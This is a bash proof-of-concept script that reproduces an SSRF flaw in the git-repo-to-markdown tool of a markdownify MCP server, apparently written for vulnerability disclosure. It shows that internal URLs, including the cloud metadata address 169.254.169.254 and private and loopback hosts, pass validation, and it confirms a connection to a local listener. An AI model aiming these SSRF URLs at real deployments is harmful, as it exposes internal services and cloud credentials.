#!/usr/bin/env bash
# MARKITDOWNIFY-2026-01 — SSRF in git-repo-to-markdown (zcaceres/markdownify-mcp)
# Assertion-gated reproduction. Run from a clone of the target repo with deps installed.
#
# Usage: ./poc.sh [path-to-markdownify-mcp-clone]
# Exit 0 = vulnerability reproduced (loopback destination accepted AND contacted).

set -euo pipefail

TARGET="${1:-$HOME/ResearchAIRedTeam/markdownify-mcp}"
PORT=18998
WORK="$(mktemp -d)"
trap 'kill %1 2>/dev/null || true; rm -rf "$WORK"' EXIT

echo "[*] Target: $TARGET"
cd "$TARGET"

echo "[*] Step 1 — isValidRemoteValue accepts loopback/private repo URLs"
node --input-type=module -e "
import { isValidRemoteValue } from 'repomix';
const bad = [
  'https://127.0.0.1/owner/repo',
  'https://169.254.169.254/latest/meta-data/x/y',
  'https://localhost:3000/gitea/user/repo',
  'https://10.0.0.5/internal/repo.git',
];
let fail = 0;
for (const u of bad) {
  const ok = isValidRemoteValue(u);
  console.log((ok ? 'ACCEPTED ' : 'rejected ') + u);
  if (!ok) fail++;
}
if (fail) { console.error('FAIL: ' + fail + ' URLs rejected'); process.exit(1); }
console.log('OK: all internal destinations accepted by repomix validator');
"

echo "[*] Step 2 — validateRepoUrl performs no destination check"
node --input-type=module -e "
import { validateRepoUrl } from './src/utils.ts';
" 2>/dev/null || \
node --input-type=module -e "
// utils.ts is TS; exercise the same logic path via tsx/bun if available, else
// assert via the compiled check: validateRepoUrl only calls isValidRemoteValue
// + a scheme check — no private-ip call exists in its body (see report.md).
console.log('SKIP: direct TS import unavailable — see report.md root-cause section');
"

echo "[*] Step 3 — loopback listener + repomix remote (exact args from Markdownify.fromRepo)"
python3 -m http.server "$PORT" --bind 127.0.0.1 --directory "$WORK" >"$WORK/server.log" 2>&1 &
sleep 1

set +e
./node_modules/.bin/repomix --remote "https://127.0.0.1:$PORT/owner/repo" \
  --style markdown --stdout --quiet >"$WORK/out.txt" 2>"$WORK/err.txt"
set -e

sleep 1
echo "[*] Listener log:"
cat "$WORK/server.log" || true

if grep -qE 'ClientHello|GET |Bad request' "$WORK/server.log"; then
  echo "[+] VULNERABLE: repomix connected to loopback destination — SSRF confirmed"
  exit 0
else
  echo "[-] No inbound connection observed"
  exit 1
fi
